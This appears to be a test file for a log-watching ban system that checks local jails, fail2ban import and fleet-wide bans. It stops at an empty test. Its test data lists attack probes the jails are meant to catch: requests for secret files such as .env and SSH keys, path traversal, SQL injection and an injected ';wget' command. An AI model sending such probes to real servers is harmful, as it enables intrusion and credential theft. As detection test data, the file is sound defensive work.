"""The local jails (jails.pat): the built-in jails on access lines and
near misses, the counting window and its threshold, the exclusions,
the local bans kept across a restart, the jails read in time from the
files; the server's side: a `local_ban` event made a fleet ban of its
kind, raised or silent, lifted when the server spares the address, the
`[[jail]]` tables and their delivery; fail2ban's outputs and log;
Postfix's lines; an event from the future; the status."""

from std.json import Json, JsonNull, JsonInt, JsonStr, JsonArray, JsonObject, json_loads, json_dumps
from std.re import regex, Regex
from vigipat.logs import (
    LogEvent,
    Decoder,
    parse_syslog,
    parse_access,
    log_event_json,
    utc_iso,
    web_event,
)
from vigipat.jails import (
    Jail,
    Hit,
    Exclusions,
    JailEngine,
    LocalBan,
    builtin_jails,
    jail_matches,
    jails_for,
    jail_json,
    jails_of_doc,
    exclusions_of_doc,
    save_local,
    load_local,
    local_ban_event,
    local_ban_json,
    local_ban_of_json,
    ban_report,
    jails_state,
    seconds_of,
    LOCAL_MAX_SECONDS,
)
from vigipat.fail2ban import (
    f2b_kind,
    f2b_fleet,
    parse_jail_list,
    parse_banned,
    parse_banip_with_time,
    parse_bantime,
    parse_f2b_log,
)
from vigipat.logread import Source, ReaderPos, initial_pos, read_jails, jail_sources
from vigipat.logagent import (
    merge_bans,
    f2b_state,
    f2b_presence,
    take_f2b,
    F2b,
    jail_round,
    next_batch,
    aged,
)
from vigipat.attacks import (
    AttackState,
    load_attack_state,
    save_attack_state,
    store_batch,
    attack_step,
    events_status,
    drop_imported_web_bans,
    restore_once,
    restore_for,
    restore_path,
    load_spare,
    read_findings,
)
from vigipat.bans import Ban, load_bans, save_bans, active_bans, bans_answer, load_unbans, Unban
from vigipat.config import AttackConf, parse_config
from vigipat.store import add_token
from vigipat.web import Site, route
from vigipat.http import Request
from fakes import temp_dir, drop

T0 = 1797761472.0

def jail(name: str) -> Jail:
    """A built-in jail.

    name: its name.
    returns: it.
    """
    for j in builtin_jails():
        if j.name == name:
            return j.clone()
    return Jail(name)

def compiled(j: Jail) -> Option[Regex]:
    """A jail's `path`, compiled.

    j: the jail.
    returns: it, None when the jail has none.
    """
    if j.path == "":
        return None
    return Some(regex(j.path).unwrap())

def web_hit(line: str) -> Hit:
    """An access line as the jails see it, with its web rule.

    line: the line.
    returns: the hit.
    """
    w = parse_access(line).unwrap()
    var tags: list[str] = []
    match web_event(w, "nginx"):
        case Some(e):
            tags.append(e.rule)
        case None:
            pass
    return Hit(w.t, w.src, tags, w.method, w.target, w.status, w.request)

def access(target: str, status: int) -> str:
    """An nginx access line of a GET.

    target: the request's target.
    status: the answer's status.
    returns: the line.
    """
    return access_of("GET " + target + " HTTP/1.1", status)

def access_of(request: str, status: int) -> str:
    """An nginx access line.

    request: the request line.
    status: the answer's status.
    returns: the line.
    """
    return f"203.0.113.9 - - [20/Dec/2026:10:11:12 +0000] \"{request}\" {status} 153 \"-\" \"Mozilla/5.0 (X11; Linux x86_64)\""

def compiled_of(p: str) -> Option[Regex]:
    """A regular expression, compiled.

    p: it, "" for none.
    returns: it, None for none.
    """
    if p == "":
        return None
    return Some(regex(p).unwrap())

def matches(name: str, line: str) -> bool:
    """Whether a built-in jail counts an access line.

    name: the jail.
    line: the line.
    returns: true when it does.
    """
    j = jail(name)
    return jail_matches(
        j,
        compiled(j),
        web_hit(line),
        compiled_of(j.ignore_path),
        compiled_of(j.request),
    )

def banning(line: str) -> list[str]:
    """The built-in jails that count an access line.

    line: the line.
    returns: their names.
    """
    var out: list[str] = []
    for j in builtin_jails():
        if matches(j.name, line):
            out.append(j.name)
    return out

def test_intrusion():
    """`web-intrusion` counts each intrusion attempt answered 4xx or 5xx
    (any method, the target decoded once, any case), the injections and
    traversals among them; `web-attack` the attacks answered 2xx; a
    legitimate error, a 3xx and an administration page answered 2xx
    count for no jail."""
    for r in [
        "GET /.git/config",
        "GET /.git",
        "GET /.GIT/HEAD",
        "GET /.svn/entries",
        "GET /.hg/store",
        "GET /.env",
        "HEAD /.env",
        "GET /app/.env.local",
        "GET /.env.bak",
        "GET /prod.env",
        "GET /.aws/credentials",
        "GET /home/.ssh/authorized_keys",
        "GET /id_rsa",
        "GET /id_ed25519.pub",
        "GET /.htpasswd",
        "GET /.git-credentials",
        "GET /.docker/config.json",
        "GET /.kube/config",
        "GET /gcp/credentials.json",
        "GET /secrets.yml",
        "GET /server.key",
        "GET /cert.pem",
        "GET /store.p12",
        "GET /etc/passwd",
        "GET /..%2f..%2fetc/passwd",
        "GET /%2e%2e/%2e%2e/etc/shadow",
        "GET /proc/self/environ",
        "GET /c:/windows/win.ini",
        "GET /backup.sql",
        "GET /db.sql.gz",
        "GET /data.sqlite",
        "GET /app.db",
        "GET /index.php.bak",
        "GET /config.old",
        "GET /.index.php.swp",
        "GET /index.php~",
        "GET /wp-config.php.save",
        "GET /backup/",
        "GET /dump",
        "GET /backup.tar.gz",
        "GET /phpinfo.php",
        "GET /info.php",
        "GET /actuator/env",
        "GET /actuator/heapdump",
        "GET /server-status",
        "GET /jenkins/login",
        "GET /traefik",
        "GET /phpmyadmin/index.php",
        "GET /pma/",
        "GET /adminer.php",
        "POST /wp-login.php",
        "POST /xmlrpc.php",
        "GET /cgi-bin/luci",
        "POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        "GET /api/config.json",
        "GET /search?q=1%20union%20select%20password",
        "GET /run?cmd=;wget%20http://x/s",
    ]:
        for st in [400, 403, 404, 405, 500]:
            line = access_of(r + " HTTP/1.1", st)
            assert (
                banning(line) == ["web-intrusion"]
                or st == 400 and banning(line) == ["web-intrusion", "web-bad-request"]
            ), f"{r} {st} {banning(line)}"
        assert len(banning(access_of(r + " HTTP/1.1", 301))) == 0, r
    # a legitimate error: no jail
    for r in [
        "GET /manifest.json",
        "GET /static/app.yaml",
        "GET /config.yml",
        "GET /php.ini",
        "GET /nginx.conf",
        "GET /next.config.cjs",
        "GET /foo:8080",
        "GET http://example.com:8080/",
        "GET /private/x",
        "GET /environment",
        "GET /.envoy",
        "GET /.github/workflows",
        "GET /.well-known/acme-challenge/x",
        "GET /.well-known/security.txt",
        "GET /favicon.ico",
        # generic application paths must not match the API config rule:
        # real sites use these folders and their visitors must not be banned
        "GET /app/config.json",
        "GET /app/v2/app-config.yml",
        "GET /service/x/config.ini",
        "GET /internal/config.json",
        "GET /admin/assets/config.json",
        "GET /portal/app-config.json",
        "GET /etcetera",
        "GET /keyboard",
        "GET /backups-guide",
        "GET /download?file=report.sql",
        "GET /api/v1/items",
        "GET /",
    ]:
        assert (
            len(banning(access_of(r + " HTTP/1.1", 404)))
            == 0
        ), f"{r} {banning(access_of(r + " HTTP/1.1", 404))}"
    # answered 2xx: an attack (it raises the web attack that worked) bans,
    # an administration page or a file a site may serve does not
    for r in [
        "GET /.git/config",
        "GET /.env",
        "GET /?id=1%27%20or%20%271%27=%271",
        "GET /..%2f..%2fetc/passwd",
    ]:
        assert banning(access_of(r + " HTTP/1.1", 200)) == ["web-attack"], r
    leak = web_event(parse_access(access("/.git/config", 200)).unwrap(), "nginx").unwrap()
    assert leak.rule == "web_leak"
    for r in ["POST /wp-login.php", "GET /phpmyadmin/", "GET /backup.zip", "GET /ca.pem"]:
        assert len(banning(access_of(r + " HTTP/1.1", 200))) == 0, r
    wi = jail("web-intrusion")
    assert (
        wi.maxretry == 1
        and wi.findtime == 300.0
        and wi.bantime == 30.0 * 86400.0
        and wi.kind == "scan"
        and wi.fleet
        and len(wi.methods) == 0
    )

def test_bad_request_and_custom_web_jail() throws ValueError:
    """`web-bad-request` counts the 400s, nginx's garbage requests
    among them; a `[[jail]]` with a path and statuses (the RStudio
    probe) counts its requests only.

    throws ValueError: a bad jail.
    """
    assert matches("web-bad-request", access("/", 400))
    assert matches("web-bad-request", access_of("-", 400))
    assert matches("web-bad-request", access_of("OPTIONS * HTTP/1.1", 400))
    assert matches(
        "web-bad-request",
        "198.51.100.4 - - [20/Dec/2026:10:11:12 +0000] \"\\x16\\x03\\x01\\x00\\xEE\\x01\" 400 157 \"-\" \"-\"",
    )
    assert not matches("web-bad-request", access("/", 404))
    c = parse_config(
        "[[jail]]\nname = \"web-rstudio-probe\"\nrequest = \"^GET /rstudio/ HTTP/1\\\\.[01]$\"\nstatuses = [302]\nmaxretry = 20\nfindtime = 60\nbantime = \"7d\"\nkind = \"scan\"\nmachines = [\"bastion\"]\n",
        "server.toml",
    )
    js = jails_for("bastion", c.jails)
    var probe = Jail("none")
    for j in js:
        if j.name == "web-rstudio-probe":
            probe = j
    assert probe.maxretry == 20 and probe.findtime == 60.0 and probe.bantime == 7.0 * 86400.0
    assert probe.request == "^GET /rstudio/ HTTP/1\\.[01]$" and probe.kind == "scan"
    r = compiled_of(probe.request)
    assert jail_matches(probe, None, web_hit(access("/rstudio/", 302)), None, r)
    assert jail_matches(probe, None, web_hit(access_of("GET /rstudio/ HTTP/1.0", 302)), None, r)
    assert not jail_matches(probe, None, web_hit(access("/rstudio/", 200)), None, r)
    assert not jail_matches(probe, None, web_hit(access("/rstudio/x", 302)), None, r)
    assert not jail_matches(probe, None, web_hit(access_of("HEAD /rstudio/ HTTP/1.1", 302)), None, r)
    assert not jail_matches(probe, None, web_hit(access_of("GET /rstudio/ HTTP/2.0", 302)), None, r)
    assert len(jails_for("mail1", c.jails)) == len(builtin_jails())

def test_rule_jails():
    """A jail of decoder rules counts the lines whose event matched one
    of them, whatever the line."""
    j = jail("sshd")
    assert jail_matches(j, None, Hit(T0, "203.0.113.9", ["ssh_invalid_user"]), None, None)
    assert jail_matches(j, None, Hit(T0, "203.0.113.9", ["ssh_preauth"]), None, None)
    assert not jail_matches(j, None, Hit(T0, "203.0.113.9", ["ssh_login"]), None, None)
    m = jail("mail-auth")
    assert jail_matches(m, None, Hit(T0, "203.0.113.9", ["mail_auth_fail"]), None, None)
    mr = jail("mail-reject")
    assert (
        mr.maxretry == 5
        and mr.findtime == 86400.0
        and mr.bantime == 86400.0
        and mr.kind == "scan"
    )
    assert jail_matches(mr, None, Hit(T0, "203.0.113.9", ["mail_reject"]), None, None)
    mu = jail("mail-unresolved")
    assert (
        mu.maxretry == 2
        and mu.findtime == 86400.0
        and mu.bantime == 86400.0
        and mu.kind == "scan"
    )
    assert jail_matches(mu, None, Hit(T0, "203.0.113.9", ["mail_unresolved"]), None, None)
    assert not jail_matches(mu, None, Hit(T0, "203.0.113.9", ["mail_reject"]), None, None)
    br = jail("web-bad-request")
    assert br.maxretry == 3 and br.findtime == 1800.0 and br.bantime == 10.0 * 86400.0
    assert not br.fleet
    # a rule jail does not count web requests by their answer
    assert not jail_matches(j, None, web_hit(access("/", 400)), None, None)

def engine(jails: list[Jail]) -> JailEngine:
    """Jails' state with jails.

    jails: the jails.
    returns: it.
    """
    var e = JailEngine()
    e.set_jails(jails)
    return e

def test_counting_window():
    """`maxretry` matches within `findtime` ban, at the last one exactly;
    matches spread wider do not; a line older than `findtime` counts
    for nothing; a banned address is not counted again."""
    var e = engine([jail("sshd")])
    ex = Exclusions()
    a = "203.0.113.9"
    assert len(e.feed(Hit(T0, a, ["ssh_fail"]), T0, ex)) == 0
    assert len(e.feed(Hit(T0 + 1.0, a, ["ssh_fail"]), T0 + 1.0, ex)) == 0
    bs = e.feed(Hit(T0 + 2.0, a, ["ssh_fail"]), T0 + 2.0, ex)
    assert len(bs) == 1 and bs[0].addr == a and bs[0].jail == "sshd" and bs[0].kind == "brute_force"
    assert bs[0].until == T0 + 2.0 + 30.0 * 86400.0
    assert e.banned(a, T0 + 3.0)
    assert len(e.feed(Hit(T0 + 3.0, a, ["ssh_fail"]), T0 + 3.0, ex)) == 0
    # three failures over more than 20 minutes: no ban
    b = "198.51.100.7"
    e.feed(Hit(T0, b, ["ssh_fail"]), T0, ex)
    e.feed(Hit(T0 + 700.0, b, ["ssh_fail"]), T0 + 700.0, ex)
    assert len(e.feed(Hit(T0 + 1300.0, b, ["ssh_fail"]), T0 + 1300.0, ex)) == 0
    assert len(e.feed(Hit(T0 + 1301.0, b, ["ssh_fail"]), T0 + 1301.0, ex)) == 1
    # lines read late, older than the window: nothing
    c = "198.51.100.8"
    for i in range(5):
        e.feed(Hit(T0, c, ["ssh_fail"]), T0 + 2000.0, ex)
    assert not e.banned(c, T0 + 2000.0)
    assert e.hits["sshd"] == 13
    # maxretry 1: the first match bans
    var w = engine([jail("web-intrusion")])
    bw = w.feed(web_hit(access("/.env", 404)), T0, ex)
    assert len(bw) == 1 and bw[0].kind == "scan"

def test_exclusions() throws ValueError:
    """No local ban for a private, loopback or CGNAT address, this
    machine's, the server's, one in `never_ban`, one the server spares
    (logged in, a fleet machine), one whose local ban the server
    lifted (until the lift ends).

    throws ValueError: a bad JSON.
    """
    doc = json_loads(
        "{\"enabled\": true, \"now\": 1000.0, \"never_ban\": [\"192.0.2.0/24\"], \"spare\": [\"198.51.100.20\"], \"unban\": [{\"addr\": \"198.51.100.30\", \"until\": 1100.0}], \"bans\": []}",
    )
    ex = exclusions_of_doc(doc, ["203.0.113.1"], ["203.0.113.2"], 5000.0)
    assert ex.reason("10.1.2.3", 5000.0) != ""
    assert ex.reason("127.0.0.1", 5000.0) != ""
    assert ex.reason("100.64.1.1", 5000.0) != ""
    assert ex.reason("203.0.113.1", 5000.0) == "this machine's address"
    assert ex.reason("203.0.113.2", 5000.0) == "the server's address"
    assert ex.reason("192.0.2.77", 5000.0) == "never_ban"
    assert ex.reason("198.51.100.20", 5000.0) == "spared by the server"
    # the lift's end is counted from the server's now: 100 s from now
    assert ex.reason("198.51.100.30", 5050.0) == "lifted by the server"
    assert ex.reason("198.51.100.30", 5101.0) == ""
    assert ex.reason("198.51.100.99", 5000.0) == ""
    var e = engine([jail("web-intrusion")])
    for a in [
        "10.1.2.3",
        "203.0.113.1",
        "203.0.113.2",
        "192.0.2.77",
        "198.51.100.20",
        "198.51.100.30",
    ]:
        line = access("/.env", 404).replace("203.0.113.9", a)
        assert len(e.feed(web_hit(line), 5000.0, ex)) == 0, a
    assert len(e.feed(web_hit(access("/.env", 404)), 5000.0, ex)) == 1

def test_lifted_by_server() throws ValueError:
    """A local ban the server lifts (the address logged in elsewhere)
    is dropped from the bans applied, and forgotten at the next prune.

    throws ValueError: a bad JSON.
    """
    var e = engine([jail("sshd")])
    nothing = Exclusions()
    for i in range(3):
        e.feed(Hit(1000.0 + float(i), "203.0.113.9", ["ssh_fail"]), 1000.0 + float(i), nothing)
    assert len(e.wanted(1010.0, nothing)) == 1
    doc = json_loads(
        "{\"enabled\": true, \"now\": 2000.0, \"never_ban\": [], \"unban\": [{\"addr\": \"203.0.113.9\", \"until\": 9000.0}], \"bans\": []}",
    )
    ex = exclusions_of_doc(doc, [], [], 1010.0)
    assert len(e.wanted(1010.0, ex)) == 0
    assert e.prune(1010.0, ex) == 1 and len(e.bans) == 0

def test_local_bans_kept() throws IoError:
    """The local bans survive a restart: kept in the state directory,
    read again, the expired ones dropped; the bans not yet sent are
    sent once.

    throws IoError: a file failed.
    """
    d = temp_dir("jails")
    var e = engine([jail("sshd")])
    ex = Exclusions()
    e.bans["203.0.113.9"] = LocalBan("203.0.113.9", "sshd", "brute_force", T0, T0 + 600.0)
    e.bans["198.51.100.7"] = LocalBan(
        "198.51.100.7",
        "fail2ban:sshd",
        "brute_force",
        T0,
        T0 + 60.0,
        true,
        false,
    )
    evs = e.to_report(10)
    assert len(evs) == 2 and evs[0].rule == "local_ban" and evs[0].source == "jail"
    e.mark_reported(evs[:1])
    assert e.unreported() == 1
    save_local(d, e)
    back = load_local(d, T0 + 100.0)
    assert len(back.bans) == 1 and back.bans["203.0.113.9"].until == T0 + 600.0
    assert back.bans["203.0.113.9"].reported
    assert back.wanted(T0 + 100.0, ex) == [("203.0.113.9", 500)]
    drop(d)

def test_merge_bans():
    """The server's bans and the local ones applied as one list, an
    address in both for its longer time."""
    m = merge_bans(
        [("203.0.113.9", 100), ("198.51.100.1", 50)],
        [("203.0.113.9", 500), ("192.0.2.9", 10)],
    )
    assert m == [("203.0.113.9", 500), ("198.51.100.1", 50), ("192.0.2.9", 10)]

def append(path: str, text: str):
    """Append to a file.

    path: the file.
    text: the text.
    """
    var f = open(path, "a").unwrap()
    f.write(text).unwrap()
    f.close()

def test_read_for_jails() throws IoError:
    """The jails read the files from their own positions: from the end
    at first, then each new line, a web line whatever its rule, a
    syslog line with its event's rule; fail2ban's decisions apart.

    throws IoError: a file failed.
    """
    d = temp_dir("jails")
    web = d + "/access.log"
    auth = d + "/auth.log"
    f2b = d + "/fail2ban.log"
    write_file(web, access("/old", 404) + "\n").unwrap()
    write_file(auth, "").unwrap()
    write_file(f2b, "").unwrap()
    sources = [Source("web", web, "nginx"), Source("syslog", auth), Source("fail2ban", f2b)]
    var pos = initial_pos(sources, T0)
    hits0, _f0, _e0 = read_jails(sources, pos, T0, 0)
    assert len(hits0) == 0
    append(web, access("/.env", 404) + "\n" + access("/", 200) + "\n")
    append(
        auth,
        "2026-12-20T10:11:12+00:00 web1 sshd[42]: Failed password for root from 203.0.113.5 port 4242 ssh2\n",
    )
    append(
        f2b,
        "2026-12-20 10:11:12,345 fail2ban.actions        [811]: NOTICE  [sshd] Ban 198.51.100.66\n",
    )
    hits, f2bl, errs = read_jails(sources, pos, T0, 0)
    assert len(errs) == 0 and len(hits) == 3
    assert hits[0].target == "/.env" and hits[0].status == 404 and hits[0].tags == ["web_leak"]
    assert hits[1].status == 200 and len(hits[1].tags) == 0
    assert hits[2].src == "203.0.113.5" and hits[2].tags == ["ssh_fail"]
    assert len(f2bl) == 1 and f2bl[0].addr == "198.51.100.66" and f2bl[0].jail == "sshd"
    # nothing new: nothing read
    hits2, f2bl2, _e2 = read_jails(sources, pos, T0, 0)
    assert len(hits2) == 0 and len(f2bl2) == 0
    assert len(jail_sources([Source("journal", "")], true)) == 2
    drop(d)

def test_fail2ban_outputs():
    """fail2ban-client's outputs and fail2ban's log; the kind of a
    jail's bans."""
    status = "Status\n|- Number of jail:\t3\n`- Jail list:\tnginx-bad-url, postfix-auth, sshd\n"
    assert parse_jail_list(status) == ["nginx-bad-url", "postfix-auth", "sshd"]
    js = "Status for the jail: sshd\n|- Filter\n|  |- Currently failed:\t0\n|  `- Journal matches:\t_SYSTEMD_UNIT=sshd.service + _COMM=sshd\n`- Actions\n   |- Currently banned:\t2\n   |- Total banned:\t9\n   `- Banned IP list:\t203.0.113.9 2001:DB8::7\n"
    assert parse_banned(js) == ["203.0.113.9", "2001:db8::7"]
    assert parse_banned("`- Banned IP list:\t\n") == []
    wt = "203.0.113.9 \t2026-12-20 10:11:12 + 3600000 = 2027-01-31 10:11:12\n198.51.100.7 \t2026-12-20 09:00:00 + 86400 = 2026-12-21 09:00:00\n"
    bans = parse_banip_with_time(wt, 3600)
    assert len(bans) == 2 and bans[0][0] == "203.0.113.9"
    # local time, an hour east of UTC
    assert utc_iso(bans[1][1]) == "2026-12-21T08:00:00Z"
    assert parse_bantime("3600000\n") == 3600000.0 and parse_bantime("-1") == 0.0
    l = parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions        [811]: NOTICE  [nginx-bad-url] Ban 203.0.113.9", 0).unwrap()
    assert l.action == "ban" and l.jail == "nginx-bad-url" and l.addr == "203.0.113.9"
    assert utc_iso(l.t) == "2026-12-20T10:11:12Z"
    u = parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions        [811]: NOTICE  [sshd] Unban 203.0.113.9", 0).unwrap()
    assert u.action == "unban"
    r = parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions        [811]: NOTICE  [sshd] Restore Ban 203.0.113.9", 0).unwrap()
    assert r.action == "ban"
    assert parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.filter         [811]: INFO    [sshd] Found 203.0.113.9 - 2026-12-20 10:11:12", 0).is_none()
    assert parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions        [811]: NOTICE  [sshd] 203.0.113.9 already banned", 0).is_none()
    assert f2b_kind("sshd") == "brute_force" and f2b_kind("postfix-auth") == "scan"
    assert f2b_kind("postfix-sasl") == "brute_force" and f2b_kind("recidive") == "brute_force"
    assert f2b_kind("nginx-bad-url") == "scan" and f2b_kind("nginx") == "scan"
    assert (
        f2b_kind("nginx-rstudio-probe") == "scan"
        and f2b_kind("postfix-illegaladdress") == "scan"
    )

def test_fail2ban_decisions():
    """fail2ban's bans followed from its log: imported, for the jail's
    bantime; its unban lifts the imported ban only; the import's state
    counts the bans not sent."""
    var e = engine([jail("sshd")])
    var f = F2b("/usr/bin/fail2ban-client")
    f.bantimes["sshd"] = 3600000.0
    f.bantimes["nginx-bad-url"] = 2592000.0
    ex = Exclusions()
    l1 = parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions [1]: NOTICE  [sshd] Ban 203.0.113.9", 0).unwrap()
    l2 = parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions [1]: NOTICE  [nginx-bad-url] Ban 198.51.100.7", 0).unwrap()
    l3 = parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions [1]: NOTICE  [sshd] Ban 10.0.0.1", 0).unwrap()
    now = l1.t
    assert take_f2b(e, f, [l1, l2, l3], now, ex) == 2
    b = e.bans["203.0.113.9"]
    assert b.imported and b.jail == "fail2ban:sshd" and b.kind == "brute_force"
    # 3600000 s (41.7 days) kept locally: under the 60 days' cap
    assert b.until == now + 3600000.0
    assert e.bans["198.51.100.7"].kind == "scan"
    ev = local_ban_event(b)
    r = ban_report(ev)
    assert (
        r.imported
        and r.kind == "brute_force"
        and r.seconds == 3600000.0
        and r.jail == "fail2ban:sshd"
    )
    # fail2ban's unban lifts nothing: the jails' own bans nor the imported
    e.bans["192.0.2.200"] = LocalBan("192.0.2.200", "sshd", "brute_force", now, now + 100.0)
    u = parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions [1]: NOTICE  [sshd] Unban 192.0.2.200", 0).unwrap()
    u2 = parse_f2b_log("2026-12-20 10:11:12,345 fail2ban.actions [1]: NOTICE  [sshd] Unban 203.0.113.9", 0).unwrap()
    assert take_f2b(e, f, [u, u2], now, ex) == 0
    assert "192.0.2.200" in e.bans and "203.0.113.9" in e.bans
    e.f2b_imported = 1313
    e.f2b_at = now
    assert f2b_state("running", e) == "running, imported 1313, 2 to send"
    e.mark_reported(e.to_report(10))
    assert (
        f2b_state("running", e) == "running, imported 1313"
        and f2b_state("absent", e) == "absent"
    )
    # a ban for ever, or longer than 60 days, is kept 60 days locally
    long = LocalBan("203.0.113.50", "fail2ban:x", "brute_force", now, now + 400.0 * 86400.0, true)
    assert e.add_ban(long, now, ex)
    assert e.bans["203.0.113.50"].until == now + LOCAL_MAX_SECONDS

def local_ban(
    t: float,
    addr: str,
    jail_name: str,
    kind: str,
    secs: int,
    imported: bool,
) -> LogEvent:
    """A `local_ban` event as an agent sends it.

    t: when.
    addr: the address.
    jail_name: the jail.
    kind: the kind.
    secs: the local ban's length.
    imported: from fail2ban.
    returns: the event.
    """
    return local_ban_event(LocalBan(addr, jail_name, kind, t, t + float(secs), imported, false))

def batch(reader: str, seq: int, evs: list[LogEvent], jails: Json) -> Json:
    """A batch as an agent sends it.

    reader: the reader's id.
    seq: its number.
    evs: the events.
    jails: the jails' state, JsonNull for none.
    returns: the JSON.
    """
    var st: dict[str, Json] = {
        "sources": JsonArray([JsonStr("journal")]),
        "missing": JsonArray([]),
        "errors": JsonArray([]),
        "bans": JsonStr("on (3)"),
    }
    if not jails.is_null():
        st["jails"] = jails.clone()
    return JsonObject(
        {
            "schema": JsonInt(1),
            "reader": JsonStr(reader),
            "seq": JsonInt(seq),
            "state": JsonObject(move st),
            "events": JsonArray([log_event_json(e) for e in evs]),
        },
    )

def test_local_ban_to_fleet() throws IoError, ValueError:
    """The server makes each local ban a fleet ban: a jail's brute force
    for `ban_days`, raised once; a scanner's for `scan_ban_days`,
    silently; an imported ban silent,
    no longer than the time it has left and `ban_days`; an address that
    logged in is not banned, its local bans lifted on every machine.

    throws IoError: a file failed.
    throws ValueError: a bad JSON or batch.
    """
    d = temp_dir("jails")
    c = AttackConf()
    var st = AttackState()
    st.good["198.51.100.20"] = T0 - 86400.0
    save_attack_state(d, st)
    evs = [
        local_ban(T0, "203.0.113.9", "sshd", "brute_force", 2592000, false),
        local_ban(T0, "203.0.113.10", "web-intrusion", "scan", 2592000, false),
        local_ban(T0, "203.0.113.11", "fail2ban:sshd", "brute_force", 3600000, true),
        local_ban(T0, "203.0.113.12", "fail2ban:sshd", "brute_force", 3600, true),
        local_ban(T0, "198.51.100.20", "sshd", "brute_force", 2592000, false),
    ]
    store_batch(d, "bastion", batch("r1", 1, evs, JsonNull), T0 + 5.0, 90.0)
    out, _summary = attack_step(d, c, T0 + 10.0)
    assert len(out) == 1
    e, level = out[0].clone()
    assert e.kind == "brute_force" and level == "INFO" and e.subject == "203.0.113.9"
    assert e.detail.contains("banned on bastion by its jail sshd for 30d")
    bans = active_bans(load_bans(d), T0 + 20.0)
    var by: dict[str, Ban] = {}
    for b in bans:
        by[b.addr] = b.clone()
    assert (
        by["203.0.113.9"].kind == "brute_force"
        and by["203.0.113.9"].expires == T0 + 10.0 + 3.0 * 86400.0
    )
    assert (
        by["203.0.113.10"].kind == "scan"
        and by["203.0.113.10"].expires == T0 + 10.0 + 3.0 * 86400.0
    )
    # imported: capped at ban_days, or the time it has left
    assert by["203.0.113.11"].expires == T0 + 10.0 + 3.0 * 86400.0
    assert by["203.0.113.12"].expires == T0 + 10.0 + 3600.0
    assert not ("198.51.100.20" in by)
    ub = load_unbans(d, T0 + 20.0)
    assert len(ub) == 1 and ub[0].addr == "198.51.100.20" and ub[0].why.contains("logged in")
    # the address that logged in is spared by the agents' jails
    assert "198.51.100.20" in load_spare(d)
    # a second local ban of the same address the same day: no second alert
    store_batch(
        d,
        "db1",
        batch(
            "r2",
            1,
            [local_ban(T0 + 30.0, "203.0.113.9", "sshd", "brute_force", 2592000, false)],
            JsonNull,
        ),
        T0 + 40.0,
        90.0,
    )
    out2, _s2 = attack_step(d, c, T0 + 50.0)
    assert len(out2) == 0
    drop(d)

def test_jails_config_and_delivery() throws IoError, ValueError:
    """`[[jail]]` tables: a built-in overridden for one machine, one
    turned off, one added; refused when bad. The agent's bans' list
    carries its jails, the addresses spared and the lifts, in its
    version.

    throws IoError: a file failed.
    throws ValueError: a bad configuration.
    """
    text = "[[jail]]\nname = \"sshd\"\nmachines = [\"mail1\"]\nmaxretry = 5\nfindtime = \"24h\"\nbantime = \"1d\"\n\n[[jail]]\nname = \"mail-reject\"\nenabled = false\n\n[[jail]]\nname = \"vpn\"\nrules = [\"vpn_fail\"]\nmaxretry = 4\nfindtime = \"10m\"\nbantime = 3600\n"
    c = parse_config(text, "server.toml")
    mail1 = jails_for("mail1", c.jails)
    bastion = jails_for("bastion", c.jails)
    var names: list[str] = [j.name for j in mail1]
    assert not ("mail-reject" in names) and "vpn" in names
    assert mail1[0].name == "sshd" and mail1[0].maxretry == 5 and mail1[0].findtime == 86400.0
    assert mail1[0].rules == bastion[0].rules
    assert bastion[0].maxretry == 3 and bastion[0].bantime == 30.0 * 86400.0
    for bad in [
        "[[jail]]\nmaxretry = 3\n",
        "[[jail]]\nname = \"x\"\nmaxretry = 3\n",
        "[[jail]]\nname = \"x\"\nrules = [\"ssh_fail\"]\nkind = \"other\"\n",
        "[[jail]]\nname = \"x\"\npath = \"([\"\n",
        "[[jail]]\nname = \"sshd\"\nmaxretry = 0\n",
        "[[jail]]\nname = \"sshd\"\nfindtime = \"soon\"\n",
        "[[jail]]\nname = \"sshd\"\nbanned = 3\n",
    ]:
        var refused = false
        try:
            parse_config(bad, "server.toml")
        except ValueError:
            refused = true
        assert refused, bad
    assert seconds_of(JsonStr("1w"), "x") == 604800.0 and seconds_of(JsonInt(90), "x") == 90.0
    # the list: jails, spare and unban in the version
    base = bans_answer(true, [], [], T0, "")
    v0 = base.get("version").unwrap().as_str().unwrap()
    var extra: dict[str, Json] = {}
    extra["jails"] = JsonArray([jail_json(j) for j in mail1])
    full = bans_answer(true, [], [], T0, "", extra)
    v1 = full.get("version").unwrap().as_str().unwrap()
    assert v1 != v0
    assert bans_answer(true, [], [], T0 + 9.0, v1, extra).get("same").is_some()
    back = jails_of_doc(full)
    assert len(back) == len(mail1) and back[0].maxretry == 5 and back[len(back) - 1].name == "vpn"
    assert len(jails_of_doc(json_loads("{\"enabled\": true}"))) == len(builtin_jails())
    # through the endpoint
    d = temp_dir("jails")
    token = add_token(d, "mail1")
    site = Site(d, c)
    var h: dict[str, str] = {"authorization": "Bearer " + token}
    g = route(site, Request("GET", "/api/v1/bans", "", h.clone(), "", "HTTP/1.1"), "127.0.0.1")
    j = json_loads(g.body)
    js = j.get("jails").unwrap().as_list().unwrap()
    assert js[0].get("maxretry").unwrap().as_int().unwrap() == 5
    assert j.get("spare").is_some() and j.get("unban").is_some()
    drop(d)

def test_future_clamped() throws IoError, ValueError:
    """An event more than a minute ahead of the server's clock is taken
    at the server's now.

    throws IoError: a file failed.
    throws ValueError: a bad batch.
    """
    d = temp_dir("jails")
    var ahead = LogEvent(
        T0 + 7200.0,
        T0 + 7300.0,
        "auth",
        "ssh_fail",
        "sshd",
        "203.0.113.9",
        "root",
        "",
    )
    var near = LogEvent(T0 + 30.0, T0 + 30.0, "auth", "ssh_fail", "sshd", "203.0.113.8", "root", "")
    store_batch(d, "web1", batch("r1", 1, [ahead, near], JsonNull), T0, 90.0)
    text = read_file(d + "/logs/_pending/web1.jsonl").unwrap()
    lines = [json_loads(x) for x in text.split("\n") if x != ""]
    assert lines[0].get("t").unwrap().as_float().unwrap() == T0
    assert lines[0].get("last").is_none()
    assert lines[1].get("t").unwrap().as_float().unwrap() == T0 + 30.0
    drop(d)

def test_jails_status() throws IoError, ValueError:
